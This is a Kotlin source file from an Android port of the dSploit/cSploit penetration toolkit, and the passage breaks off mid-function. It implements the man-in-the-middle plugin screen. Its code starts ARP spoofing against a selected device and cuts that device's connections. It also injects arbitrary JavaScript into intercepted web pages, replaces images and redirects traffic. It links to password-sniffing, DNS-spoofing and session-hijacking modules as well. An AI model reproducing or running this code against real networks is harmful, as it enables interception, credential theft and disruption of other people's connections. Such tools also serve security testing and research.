/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.plugins.mitm

import android.annotation.TargetApi
import android.content.ActivityNotFoundException
import android.content.Context
import android.content.Intent
import android.content.res.ColorStateList
import android.graphics.Color
import android.net.Uri
import android.os.AsyncTask
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.MediaStore.MediaColumns
import android.view.LayoutInflater
import android.view.View
import android.view.View.OnClickListener
import android.view.ViewGroup
import android.widget.ArrayAdapter
import android.widget.ImageView
import android.widget.ListView
import android.widget.ProgressBar
import android.widget.TextView
import android.widget.Toast
import org.csploit.android.R
import org.csploit.android.SettingsActivity
import org.csploit.android.SettingsFragment
import org.csploit.android.core.Child
import org.csploit.android.core.ChildManager
import org.csploit.android.core.Logger
import org.csploit.android.core.Plugin
import org.csploit.android.core.System
import org.csploit.android.gui.BottomNav
import org.csploit.android.gui.LiveLog
import org.csploit.android.gui.dialogs.ChoiceDialog
import org.csploit.android.gui.dialogs.ChoiceDialog.ChoiceDialogListener
import org.csploit.android.gui.dialogs.ConfirmDialog
import org.csploit.android.gui.dialogs.ConfirmDialog.ConfirmDialogListener
import org.csploit.android.gui.dialogs.CustomFilterDialog
import org.csploit.android.gui.dialogs.CustomFilterDialog.CustomFilterDialogListener
import org.csploit.android.gui.dialogs.ErrorDialog
import org.csploit.android.gui.dialogs.FinishDialog
import org.csploit.android.gui.dialogs.InputDialog
import org.csploit.android.gui.dialogs.InputDialog.InputDialogListener
import org.csploit.android.gui.dialogs.RedirectionDialog
import org.csploit.android.gui.dialogs.RedirectionDialog.RedirectionDialogListener
import org.csploit.android.net.Network
import org.csploit.android.net.Target
import org.csploit.android.net.http.proxy.Proxy
import org.csploit.android.net.http.proxy.Proxy.ProxyFilter
import org.csploit.android.plugins.mitm.SpoofSession.OnSessionReadyListener
import org.csploit.android.plugins.mitm.hijacker.Hijacker
import org.csploit.android.tools.ArpSpoof
import java.io.BufferedReader
import java.io.FileReader
import java.net.URL
import java.util.ArrayList
import java.util.regex.Pattern
import java.util.regex.PatternSyntaxException

//TODO: completely rewrite this class, it's monstrous
open class MITM : Plugin(
    R.string.mitm,
    R.string.mitm_desc,
    arrayOf(Target.Type.ENDPOINT, Target.Type.NETWORK),
    R.layout.plugin_mitm,
    R.drawable.ic_hex_mitm
) {

    private var mActionListView: ListView? = null
    private var mActionAdapter: ActionAdapter? = null
    private var mActions: ArrayList<Action> = ArrayList<Action>()
    private var mImagePicker: Intent? = null
    private var mScriptPicker: Intent? = null
    private var mCurrentActivity: ProgressBar? = null
    private var mSpoofSession: SpoofSession? = null
    private var mConnectionKillerProcess: Child? = null
    private var mLog: LiveLog? = null
    private var mHeaderSubtitle: TextView? = null
    private var mTargetName: TextView? = null
    private var mTargetDetail: TextView? = null
    private var mStateChip: TextView? = null
    private var mStopSession: TextView? = null
    private var mRunningActionName: String? = null

    internal class Action(
        @JvmField var name: String?,
        @JvmField var description: String?,
        @JvmField var resourceId: Int,
        @JvmField var listener: OnClickListener?,
        @JvmField var enabler: ActionEnabler?
    ) {

        constructor(
            name: String?,
            description: String?,
            listener: OnClickListener?
        ) : this(name, description, R.drawable.ic_hex_plugin, listener, null)

        interface ActionEnabler {
            fun isEnabled(): Boolean
        }
    }

    internal inner class ActionAdapter(
        layoutId: Int,
        actions: ArrayList<Action>
    ) : ArrayAdapter<Action>(this@MITM, layoutId, actions) {

        private var mLayoutId: Int = 0
        private var mActions: ArrayList<Action>

        open inner class ActionHolder {
            @JvmField
            var icon: ImageView? = null

            @JvmField
            var name: TextView? = null

            @JvmField
            var description: TextView? = null

            @JvmField
            var activity: ProgressBar? = null
        }

        init {
            mLayoutId = layoutId
            mActions = actions
        }

        @TargetApi(Build.VERSION_CODES.JELLY_BEAN)
        override fun getView(
            position: Int,
            convertView: View?,
            parent: ViewGroup
        ): View {
            var row = convertView
            var holder: ActionHolder? = null

            if (row == null) {
                val inflater = this@MITM.getSystemService(
                    Context.LAYOUT_INFLATER_SERVICE
                ) as LayoutInflater
                row = inflater.inflate(mLayoutId, parent, false)
                // Diseno 04: tarjeta negra con borde verde fosforescente,
                // icono en su caja y textos blanco/verde palido.
                row!!.setBackgroundResource(R.drawable.bg_design04_card)
                holder = ActionHolder()
                holder.icon = row.findViewById<ImageView>(R.id.actionIcon)
                holder.name = row.findViewById<TextView>(R.id.itemName)
                holder.description =
                    row.findViewById<TextView>(R.id.itemDescription)
                holder.activity =
                    row.findViewById<ProgressBar>(R.id.itemActivity)
                row.setTag(holder)
            } else
                holder = row.getTag() as ActionHolder

            val action = mActions.get(position)

            holder!!.icon!!.setImageResource(action.resourceId)
            holder.icon!!.setBackgroundResource(R.drawable.bg_design04_icon)
            holder.icon!!.setPadding(dp(8), dp(8), dp(8), dp(8))
            holder.name!!.setText(action.name)
            holder.name!!.setTextColor(Color.WHITE)
            holder.description!!.setText(action.description)
            holder.description!!.setTextColor(Color.rgb(0xB9, 0xD8, 0xC0))
            holder.activity!!.setIndeterminateTintList(
                ColorStateList.valueOf(Color.rgb(0x39, 0xFF, 0x6A))
            )
            // Las filas se reciclan al desplazar: el indicador sigue
            // a la accion en curso, no a la vista reutilizada.
            holder.activity!!.setVisibility(
                if (action.name == mRunningActionName)
                    View.VISIBLE else View.INVISIBLE
            )

            val enabled = action.enabler == null || action.enabler!!.isEnabled()
            row.setEnabled(enabled)
            row.setAlpha(if (enabled) 1f else 0.45f)
            row.setOnClickListener(object : OnClickListener {
                override fun onClick(v: View) {
                    if (mLog != null)
                        mLog!!.log("Acción: " + action.name + ".")
                    if (action.listener != null)
                        action.listener!!.onClick(v)
                    refreshSessionHeader()
                    // Algunas acciones confirman en dialogo o fallan de
                    // forma asincrona; el estado se relee poco despues.
                    Handler(Looper.getMainLooper()).postDelayed(
                        object : Runnable {
                            override fun run() {
                                refreshSessionHeader()
                            }
                        }, 1200
                    )
                }
            })

            return row
        }
    }

    private fun dp(value: Int): Int {
        return Math.round(value * getResources().getDisplayMetrics().density)
    }

    private fun isSessionRunning(): Boolean {
        if (mSpoofSession != null || mConnectionKillerProcess != null)
            return true
        if (mActionListView == null)
            return false
        for (i in 0 until mActionListView!!.getChildCount()) {
            val row = mActionListView!!.getChildAt(i)
            if (row == null || row.getTag() !is ActionAdapter.ActionHolder)
                continue
            val activity = (row.getTag() as ActionAdapter.ActionHolder).activity
            if (activity != null && activity.getVisibility() == View.VISIBLE)
                return true
        }
        return false
    }

    private fun syncRunningAction() {
        if (mActionListView == null)
            return
        for (i in 0 until mActionListView!!.getChildCount()) {
            val row = mActionListView!!.getChildAt(i)
            if (row == null || row.getTag() !is ActionAdapter.ActionHolder)
                continue
            val activity = (row.getTag() as ActionAdapter.ActionHolder).activity
            val position = mActionListView!!.getPositionForView(row)
            if (activity != null && activity.getVisibility() == View.VISIBLE &&
                position >= 0 && position < mActions.size
            ) {
                mRunningActionName = mActions.get(position).name
                return
            }
        }
        if (!isSessionRunning())
            mRunningActionName = null
    }

    /** Cabecera de la sesion con objetivo, red y estado reales. */
    private fun refreshSessionHeader() {
        syncRunningAction()
        if (mTargetName == null)
            return
        val target: Target? = System.getCurrentTarget()
        val network: Network? = System.getNetwork()
        var networkLabel = ""
        if (network != null) {
            val ssid: String? = network.getSSID()
            networkLabel = if (ssid != null && !ssid.isEmpty())
                ssid else network.getNetworkRepresentation()
        }
        if (mHeaderSubtitle != null)
            mHeaderSubtitle!!.setText(
                if (networkLabel.isEmpty())
                    "MitM" else networkLabel + " · MitM"
            )
        mTargetName!!.setText(
            if (target == null) "Sin objetivo" else target.toString()
        )
        val detail: String
        if (target == null)
            detail = "Elige un objetivo en Dispositivos"
        else if (target.getType() == Target.Type.NETWORK)
            detail = "Red completa · " + target.getDisplayAddress()
        else if (network != null && network.haveGateway() &&
            network.getGatewayAddress() != null
        )
            detail = target.getDisplayAddress() + " · Puerta " +
                network.getGatewayAddress()!!.getHostAddress()
        else if (network != null && network.isTetheringEnabled())
            detail = target.getDisplayAddress() + " · Tethering activo"
        else
            detail = target.getDisplayAddress() + " · Sin puerta de enlace"
        mTargetDetail!!.setText(detail)

        val running = isSessionRunning()
        mStateChip!!.setText(if (running) "● En vivo" else "○ Sin sesión")
        mStateChip!!.setTextColor(
            if (running)
                Color.rgb(0x39, 0xFF, 0x6A) else Color.rgb(0xB9, 0xD8, 0xC0)
        )
        if (mStopSession != null) {
            mStopSession!!.setAlpha(if (running) 1f else 0.35f)
            mStopSession!!.setTextColor(
                if (running)
                    Color.rgb(0x39, 0xFF, 0x6A) else Color.rgb(0xB9, 0xD8, 0xC0)
            )
        }
        val actions = findViewById<TextView>(R.id.mitmStatActions)
        if (actions != null)
            actions.setText(mActions.size.toString())
        val proxy = findViewById<TextView>(R.id.mitmStatProxyPort)
        if (proxy != null)
            proxy.setText(System.HTTP_PROXY_PORT.toString())
        val server = findViewById<TextView>(R.id.mitmStatServerPort)
        if (server != null)
            server.setText(System.HTTP_SERVER_PORT.toString())
        val https = findViewById<TextView>(R.id.mitmStatHttpsPort)
        if (https != null)
            https.setText(System.HTTPS_REDIR_PORT.toString())
    }

    @Deprecated("Deprecated in Java")
    protected override fun onActivityResult(
        request: Int,
        result: Int,
        intent: Intent?
    ) {
        super.onActivityResult(request, result, intent)

        if (request == SELECT_PICTURE && result == RESULT_OK) {
            try {
                val uri: Uri? = intent!!.getData()
                var fileName: String? = null
                var mimeType: String? = null

                if (uri != null) {
                    val columns = arrayOf(MediaColumns.DATA)
                    val cursor = getContentResolver().query(
                        uri, columns, null, null, null
                    )
                    cursor!!.moveToFirst()

                    val index = cursor.getColumnIndex(MediaColumns.DATA)
                    if (index != -1) {
                        fileName = cursor.getString(index)
                    }

                    cursor.close()
                }

                if (fileName == null) {
                    setStoppedState()
                    ErrorDialog(
                        getString(R.string.error),
                        getString(R.string.error_filepath2), this@MITM
                    ).show()
                } else {
                    mimeType = System.getImageMimeType(fileName)
                    mSpoofSession = SpoofSession(true, true, fileName, mimeType)

                    if (mCurrentActivity != null)
                        if (mCurrentActivity != null)
                            mCurrentActivity!!.setVisibility(View.VISIBLE)

                    mSpoofSession!!.start(object : OnSessionReadyListener {
                        override fun onSessionReady() {
                            this@MITM.runOnUiThread(object : Runnable {
                                override fun run() {
                                    System.getProxy()!!.setFilter(
                                        object : Proxy.ProxyFilter {
                                            override fun onDataReceived(
                                                headers: String?,
                                                data: String?
                                            ): String? {
                                                var data = data
                                                val resource = System.getServer()!!
                                                    .getResourceURL()

                                                // handle img tags
                                                data = data!!.replace(
                                                    Regex(
                                                        "(?i)<img([^/]+)src=(['\"])[^'\"]+(['\"])"
                                                    ),
                                                    "<img$1src=$2" + resource + "$3"
                                                )

                                                // handle css background declarations
                                                data = data.replace(
                                                    Regex(
                                                        "(?i)background\\s*(:|-)\\s*url\\s*[\\(|:][^\\);]+\\)?.*"
                                                    ),
                                                    "background: url(" + resource + ")"
                                                )

                                                return data
                                            }
                                        }
                                    )

                                    Toast.makeText(
                                        this@MITM,
                                        getString(R.string.tap_again),
                                        Toast.LENGTH_LONG
                                    ).show()
                                }
                            })
                        }

                        override fun onError(error: String?, resId: Int) {
                            var error = error
                            error = if (error == null) getString(resId) else error
                            setSpoofErrorState(error)
                        }
                    })
                }
            } catch (e: Exception) {
                System.errorLogging(e)
            }
        } else if (request == SELECT_SCRIPT && result == RESULT_OK) {
            var fileName: String? = null

            if (intent != null && intent.getData() != null)
                fileName = intent.getData()!!.getPath()

            if (fileName == null) {
                ErrorDialog(
                    getString(R.string.error),
                    getString(R.string.error_filepath), this@MITM
                ).show()
            } else {
                try {
                    val buffer = StringBuffer()
                    val reader = BufferedReader(FileReader(fileName))
                    val buf = CharArray(1024)
                    var read = 0
                    var js = ""

                    while (true) {
                        read = reader.read(buf)
                        if (read == -1)
                            break
                        buffer.append(String(buf, 0, read))
                    }
                    reader.close()

                    js = buffer.toString().trim()

                    if (!js.startsWith("<script") && !js.startsWith("<SCRIPT"))
                        js = "<script type=\"text/javascript\">\n" + js +
                            "\n</script>\n"

                    mCurrentActivity!!.setVisibility(View.VISIBLE)

                    Toast.makeText(
                        this@MITM, getString(R.string.tap_again),
                        Toast.LENGTH_LONG
                    ).show()

                    val code = js
                    mSpoofSession = SpoofSession()
                    mSpoofSession!!.start(object : OnSessionReadyListener {
                        override fun onSessionReady() {
                            System.getProxy()!!.setFilter(object : Proxy.ProxyFilter {
                                override fun onDataReceived(
                                    headers: String?,
                                    data: String?
                                ): String? {
                                    return data!!.replace(
                                        Regex("(?i)</head>"),
                                        code + "</head>"
                                    )
                                }
                            })
                        }

                        override fun onError(error: String?, resId: Int) {
                            var error = error
                            error = if (error == null) getString(resId) else error
                            setSpoofErrorState(error)
                        }
                    })
                } catch (e: Exception) {
                    ErrorDialog(
                        getString(R.string.error),
                        getString(R.string.unexpected_file_error) + e.message,
                        this@MITM
                    ).show()
                }
            }
        } else if (request == SettingsFragment.SETTINGS_DONE) {
            CheckForOpenPortsTask().execute()
        }
    }

    open inner class CheckForOpenPortsTask : AsyncTask<Void, Void, Boolean>() {
        private var mMessage: String? = null

        @Deprecated("Deprecated in Java")
        protected override fun doInBackground(vararg dummy: Void): Boolean {
            /*
             * Check if needed ports are available, otherwise inform the user.
             */
            if (!System.isPortAvailable(System.HTTP_PROXY_PORT))
                mMessage = getString(R.string.the_port) +
                    System.HTTP_PROXY_PORT +
                    getString(R.string.error_proxy_port)
            else if (!System.isPortAvailable(System.HTTP_SERVER_PORT))
                mMessage = getString(R.string.the_port) +
                    System.HTTP_SERVER_PORT +
                    getString(R.string.error_mitm_port)
            else if (System.getSettings()
                    .getBoolean("PREF_HTTPS_REDIRECT", true) &&
                !System.isPortAvailable(System.HTTPS_REDIR_PORT)
            )
                mMessage = getString(R.string.the_port) +
                    System.HTTPS_REDIR_PORT +
                    getString(R.string.error_https_port)
            else
                mMessage = null

            return true
        }

        @Deprecated("Deprecated in Java")
        protected override fun onPostExecute(result: Boolean) {
            if (mMessage != null) {
                ConfirmDialog(
                    getString(R.string.warning), mMessage, this@MITM,
                    object : ConfirmDialogListener {
                        override fun onConfirm() {
                            startActivityForResult(
                                Intent(
                                    this@MITM, SettingsActivity::class.java
                                ), SettingsFragment.SETTINGS_DONE
                            )
                        }

                        override fun onCancel() {
                            FinishDialog(
                                getString(R.string.error),
                                getString(R.string.error_mitm_ports), this@MITM
                            ).show()
                        }
                    }
                ).show()
            }
        }
    }

    private fun setSpoofErrorState(error: String?) {
        this@MITM.runOnUiThread(object : Runnable {
            override fun run() {
                ErrorDialog(
                    getString(R.string.error), error, this@MITM
                ).show()
                if (mLog != null)
                    mLog!!.log("Error de sesión: " + error)

                mCurrentActivity = null
                setStoppedState()
            }
        })
    }

    private fun setStoppedState() {
        val somethingIsRunning = isSessionRunning()

        if (somethingIsRunning) {
            Logger.debug("Stopping current jobs ...")

            if (mSpoofSession != null) {
                mSpoofSession!!.stop()
                mSpoofSession = null
            }
            // El boton de parada de la cabecera tambien debe matar el
            // cortador de conexiones y devolver el reenvio en
            // tethering, igual que tocar su accion otra vez.
            if (mConnectionKillerProcess != null) {
                mConnectionKillerProcess!!.kill(2)
                mConnectionKillerProcess = null
            }
            val network: Network? = System.getNetwork()
            if (network != null && !network.haveGateway() &&
                network.isTetheringEnabled()
            )
                System.setForwarding(true)

            if (mActionListView != null) {
                for (i in 0 until mActionListView!!.getChildCount()) {
                    val row = mActionListView!!.getChildAt(i)
                    if (row == null ||
                        row.getTag() !is ActionAdapter.ActionHolder
                    )
                        continue
                    val activity =
                        (row.getTag() as ActionAdapter.ActionHolder).activity
                    if (activity != null)
                        activity.setVisibility(View.INVISIBLE)
                }
            }
            mRunningActionName = null
            if (mLog != null)
                mLog!!.log("Sesión detenida.")
        }
        refreshSessionHeader()
    }

    public override fun onCreate(savedInstanceState: Bundle?) {
        val themePrefs = getSharedPreferences("THEME", 0)
        val isDark: Boolean = themePrefs.getBoolean("isDark", true)
        if (isDark) {
            setTheme(R.style.DarkTheme)
        } else {
            setTheme(R.style.AppTheme)
        }
        super.onCreate(savedInstanceState)

        CheckForOpenPortsTask().execute()

        mActionListView = findViewById<ListView>(R.id.actionListView)
        mActionAdapter = ActionAdapter(
            R.layout.plugin_mitm_list_item, mActions
        )

        mActionListView!!.setAdapter(mActionAdapter)

        mLog = LiveLog(this)
        mHeaderSubtitle = findViewById<TextView>(R.id.mitmHeaderSubtitle)
        mTargetName = findViewById<TextView>(R.id.mitmTargetName)
        mTargetDetail = findViewById<TextView>(R.id.mitmTargetDetail)
        mStateChip = findViewById<TextView>(R.id.mitmStateChip)
        mStopSession = findViewById<TextView>(R.id.mitmStopSession)
        BottomNav.setup(
            this, findViewById<View>(R.id.mitmRoot),
            BottomNav.TOOLS, null
        )
        findViewById<View>(R.id.mitmBack).setOnClickListener(
            object : OnClickListener {
                override fun onClick(v: View) {
                    onBackPressed()
                }
            }
        )
        findViewById<View>(R.id.mitmMenu).setOnClickListener(
            object : OnClickListener {
                override fun onClick(v: View) {
                    // Ajustes reales de puertos/proxy de la sesion.
                    startActivityForResult(
                        Intent(this@MITM, SettingsActivity::class.java),
                        SettingsFragment.SETTINGS_DONE
                    )
                }
            }
        )
        mStopSession!!.setOnClickListener(object : OnClickListener {
            override fun onClick(v: View) {
                if (isSessionRunning())
                    setStoppedState()
                else
                    Toast.makeText(
                        this@MITM, "Sin sesión activa",
                        Toast.LENGTH_SHORT
                    ).show()
            }
        })

        mImagePicker = Intent(
            Intent.ACTION_PICK,
            android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        )
        mImagePicker!!.setType("image/*")
        mImagePicker!!.putExtra(Intent.EXTRA_LOCAL_ONLY, true)

        mScriptPicker = Intent()
        mScriptPicker!!.addCategory(Intent.CATEGORY_OPENABLE)
        mScriptPicker!!.setType("text/*")
        mScriptPicker!!.setAction(Intent.ACTION_GET_CONTENT)
        mScriptPicker!!.putExtra(Intent.EXTRA_LOCAL_ONLY, true)

        mActions.add(
            Action(
                getString(R.string.mitm_simple_sniff),
                getString(R.string.mitm_simple_sniff_desc),
                R.drawable.ic_hex_mitm_sniffer,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        setStoppedState()

                        startActivity(
                            Intent(
                                this@MITM,
                                Sniffer::class.java
                            )
                        )
                        overridePendingTransition(
                            R.anim.fadeout, R.anim.fadein
                        )
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_password_sniff),
                getString(R.string.mitm_password_sniff_desc),
                R.drawable.ic_hex_mitm_passwords,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        setStoppedState()

                        startActivity(
                            Intent(
                                this@MITM,
                                PasswordSniffer::class.java
                            )
                        )
                        overridePendingTransition(
                            R.anim.fadeout, R.anim.fadein
                        )
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_dns_spoofing),
                getString(R.string.mitm_dns_spoofing_desc),
                R.drawable.ic_hex_mitm_dns,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        setStoppedState()

                        startActivity(
                            Intent(
                                this@MITM,
                                DNSSpoofing::class.java
                            )
                        )
                        overridePendingTransition(
                            R.anim.fadeout, R.anim.fadein
                        )
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_session_hijack),
                getString(R.string.mitm_session_hijack_desc),
                R.drawable.ic_hex_mitm_hijack,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        setStoppedState()

                        startActivity(
                            Intent(
                                this@MITM,
                                Hijacker::class.java
                            )
                        )
                        overridePendingTransition(
                            R.anim.fadeout, R.anim.fadein
                        )
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_connection_kill),
                getString(R.string.mitm_connection_kill_desc),
                R.drawable.ic_hex_mitm_kill,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        val activity =
                            v.findViewById<ProgressBar>(R.id.itemActivity)

                        if (activity.getVisibility() == View.INVISIBLE) {
                            if (System.getCurrentTarget()!!.getType() !=
                                Target.Type.ENDPOINT
                            ) {
                                ErrorDialog(
                                    getString(R.string.error),
                                    getString(
                                        R.string.mitm_connection_kill_error
                                    ), this@MITM
                                ).show()
                            } else if (!System.getNetwork()!!.haveGateway() &&
                                !System.getNetwork()!!.isTetheringEnabled()
                            ) {
                                ErrorDialog(
                                    getString(R.string.error),
                                    "Connection killer requires a gateway or active Tethering",
                                    this@MITM
                                ).show()
                            } else {
                                setStoppedState()

                                try {
                                    if (System.getNetwork()!!.haveGateway()) {
                                        mConnectionKillerProcess =
                                            System.getTools().arpSpoof.spoof(
                                                System.getCurrentTarget()!!,
                                                object :
                                                    ArpSpoof.ArpSpoofReceiver() {

                                                    override fun onStart(
                                                        cmd: String?
                                                    ) {
                                                        super.onStart(cmd)
                                                        System.setForwarding(false)
                                                    }

                                                    override fun onError(
                                                        line: String?
                                                    ) {
                                                        this@MITM.runOnUiThread(
                                                            object : Runnable {
                                                                override fun run() {
                                                                    Toast.makeText(
                                                                        this@MITM,
                                                                        "arpspoof error",
                                                                        Toast.LENGTH_LONG
                                                                    ).show()
                                                                    activity.setVisibility(
                                                                        View.INVISIBLE
                                                                    )
                                                                    mConnectionKillerProcess =
                                                                        null
                                                                    mRunningActionName =
                                                                        null
                                                                    refreshSessionHeader()
                                                                }
                                                            }
                                                        )
                                                    }
                                                }
                                            )
                                    } else {
                                        mConnectionKillerProcess = null
                                        System.setForwarding(false)
                                    }

                                    activity.setVisibility(View.VISIBLE)

                                    Toast.makeText(
                                        this@MITM,
                                        getString(R.string.tap_again),
                                        Toast.LENGTH_LONG
                                    ).show()
                                } catch (
                                    e: ChildManager.ChildNotStartedException
                                ) {
                                    Toast.makeText(
                                        this@MITM,
                                        getString(R.string.child_not_started),
                                        Toast.LENGTH_LONG
                                    ).show()
                                }
                            }
                        } else {
                            if (mConnectionKillerProcess != null) {
                                mConnectionKillerProcess!!.kill(2)
                                mConnectionKillerProcess = null
                            }

                            if (!System.getNetwork()!!.haveGateway() &&
                                System.getNetwork()!!.isTetheringEnabled()
                            ) {
                                System.setForwarding(true)
                            }

                            activity.setVisibility(View.INVISIBLE)
                        }
                    }
                }, object : Action.ActionEnabler {
                    override fun isEnabled(): Boolean {
                        val network: Network? = System.getNetwork()
                        return network != null && (network.haveGateway() ||
                            network.isTetheringEnabled())
                    }
                }
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_redirect),
                getString(R.string.mitm_redirect_desc),
                R.drawable.ic_hex_mitm_redirect,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        val activity =
                            v.findViewById<ProgressBar>(R.id.itemActivity)

                        if (activity.getVisibility() == View.INVISIBLE) {
                            setStoppedState()

                            RedirectionDialog(
                                getString(R.string.mitm_redirection), this@MITM,
                                object : RedirectionDialogListener {
                                    override fun onInputEntered(
                                        address: String,
                                        port: String
                                    ) {
                                        var address = address
                                        if (!address.isEmpty() &&
                                            !port.isEmpty()
                                        ) {
                                            try {
                                                val iport =
                                                    Integer.parseInt(port)

                                                if (iport <= 0 || iport > 65535)
                                                    throw Exception(
                                                        getString(
                                                            R.string.error_port_outofrange
                                                        )
                                                    )

                                                address = if (
                                                    address.startsWith("http")
                                                ) address
                                                else "http://" + address

                                                val url = URL(address)
                                                address = url.getHost()

                                                activity.setVisibility(
                                                    View.VISIBLE
                                                )
                                                Toast.makeText(
                                                    this@MITM,
                                                    getString(R.string.tap_again),
                                                    Toast.LENGTH_LONG
                                                ).show()

                                                val faddress = address
                                                val fport = iport

                                                mSpoofSession = SpoofSession()

                                                mSpoofSession!!.start(
                                                    object :
                                                        OnSessionReadyListener {
                                                        override fun onSessionReady() {
                                                            System.getProxy()!!
                                                                .setRedirection(
                                                                    faddress,
                                                                    fport
                                                                )
                                                        }

                                                        override fun onError(
                                                            error: String?,
                                                            resId: Int
                                                        ) {
                                                            var error = error
                                                            error = if (
                                                                error == null
                                                            ) getString(resId)
                                                            else error
                                                            setSpoofErrorState(
                                                                error
                                                            )
                                                        }
                                                    }
                                                )
                                            } catch (e: Exception) {
                                                ErrorDialog(
                                                    getString(R.string.error),
                                                    e.message, this@MITM
                                                ).show()
                                            }
                                        } else
                                            ErrorDialog(
                                                getString(R.string.error),
                                                getString(
                                                    R.string.error_invalid_address_or_port
                                                ), this@MITM
                                            ).show()
                                    }
                                }
                            ).show()
                        } else
                            setStoppedState()
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_image_replace),
                getString(R.string.mitm_image_replace_desc),
                R.drawable.ic_hex_mitm_image,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        val activity =
                            v.findViewById<ProgressBar>(R.id.itemActivity)

                        if (activity.getVisibility() == View.INVISIBLE) {
                            setStoppedState()

                            ChoiceDialog(
                                this@MITM, getString(R.string.choose_source),
                                arrayOf(
                                    getString(R.string.local_images), "Web URL"
                                ),
                                object : ChoiceDialogListener {
                                    override fun onChoice(choice: Int) {
                                        if (choice == 0) {
                                            try {
                                                mCurrentActivity = activity
                                                startActivityForResult(
                                                    mImagePicker!!, SELECT_PICTURE
                                                )
                                            } catch (
                                                e: ActivityNotFoundException
                                            ) {
                                                ErrorDialog(
                                                    getString(R.string.error),
                                                    getString(
                                                        R.string.error_image_intent
                                                    ), this@MITM
                                                ).show()
                                            }
                                        } else {
                                            InputDialog(
                                                getString(R.string.image),
                                                getString(
                                                    R.string.enter_image_url
                                                ),
                                                "",
                                                true,
                                                false,
                                                this@MITM,
                                                object : InputDialogListener {
                                                    override fun onInputEntered(
                                                        input: String
                                                    ) {
                                                        var image = input.trim()

                                                        if (!image.isEmpty()) {
                                                            image = if (
                                                                image.startsWith(
                                                                    "http"
                                                                )
                                                            ) image
                                                            else "http://" + image

                                                            activity.setVisibility(
                                                                View.VISIBLE
                                                            )

                                                            val resource = image
                                                            mSpoofSession =
                                                                SpoofSession()
                                                            try {
                                                                mSpoofSession!!
                                                                    .start(
                                                                        object :
                                                                            OnSessionReadyListener {
                                                                            override fun onSessionReady() {
                                                                                System.getProxy()!!
                                                                                    .setFilter(
                                                                                        object :
                                                                                            ProxyFilter {
                                                                                            override fun onDataReceived(
                                                                                                headers: String?,
                                                                                                data: String?
                                                                                            ): String? {
                                                                                                var data =
                                                                                                    data
                                                                                                // handle img tags
                                                                                                data =
                                                                                                    data!!.replace(
                                                                                                        Regex(
                                                                                                            "(?i)<img([^/]+)src=(['\"])[^'\"]+(['\"])"
                                                                                                        ),
                                                                                                        "<img$1src=$2" + resource + "$3"
                                                                                                    )

                                                                                                // handle css background declarations
                                                                                                data =
                                                                                                    data.replace(
                                                                                                        Regex(
                                                                                                            "(?i)background\\s*(:|-)\\s*url\\s*[\\(|:][^\\);]+\\)?.*"
                                                                                                        ),
                                                                                                        "background: url(" + resource + ")"
                                                                                                    )

                                                                                                return data
                                                                                            }
                                                                                        }
                                                                                    )
                                                                            }

                                                                            override fun onError(
                                                                                error: String?,
                                                                                resId: Int
                                                                            ) {
                                                                                var error =
                                                                                    error
                                                                                error =
                                                                                    if (error == null)
                                                                                        getString(
                                                                                            resId
                                                                                        )
                                                                                    else
                                                                                        error
                                                                                setSpoofErrorState(
                                                                                    error
                                                                                )
                                                                            }
                                                                        }
                                                                    )

                                                                Toast.makeText(
                                                                    this@MITM,
                                                                    getString(
                                                                        R.string.tap_again
                                                                    ),
                                                                    Toast.LENGTH_LONG
                                                                ).show()
                                                            } catch (
                                                                e: ChildManager.ChildNotStartedException
                                                            ) {
                                                                Toast.makeText(
                                                                    this@MITM,
                                                                    getString(
                                                                        R.string.child_not_started
                                                                    ),
                                                                    Toast.LENGTH_LONG
                                                                ).show()
                                                            }
                                                        } else
                                                            ErrorDialog(
                                                                getString(
                                                                    R.string.error
                                                                ),
                                                                getString(
                                                                    R.string.error_image_url
                                                                ), this@MITM
                                                            ).show()
                                                    }
                                                }
                                            ).show()
                                        }
                                    }
                                }
                            ).show()
                        } else {
                            mCurrentActivity = null
                            setStoppedState()
                        }
                    }
                }, null
            )
        )

        mActions.add(
            Action(
                getString(R.string.mitm_video_replace),
                getString(R.string.mitm_video_replace_desc),
                R.drawable.ic_hex_mitm_video,
                object : OnClickListener {
                    override fun onClick(v: View) {
                        if (!System.checkNetworking(this@MITM))
                            return

                        val activity =
                            v.findViewById<ProgressBar>(R.id.itemActivity)

                        if (activity.getVisibility() == View.INVISIBLE) {
                            setStoppedState()

                            InputDialog(
                                getString(R.string.video),
                                getString(R.string.enter_video_url),
                                "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
                                true,
                                false,
                                this@MITM,
                                object : InputDialogListener {
                                    override fun onInputEntered(input: String) {
                                        val video = input.trim()
                                        val matcher =
                                            YOUTUBE_PATTERN.matcher(input)

                                        if (!video.isEmpty() &&
                                            matcher != null && matcher.find()
                                        ) {
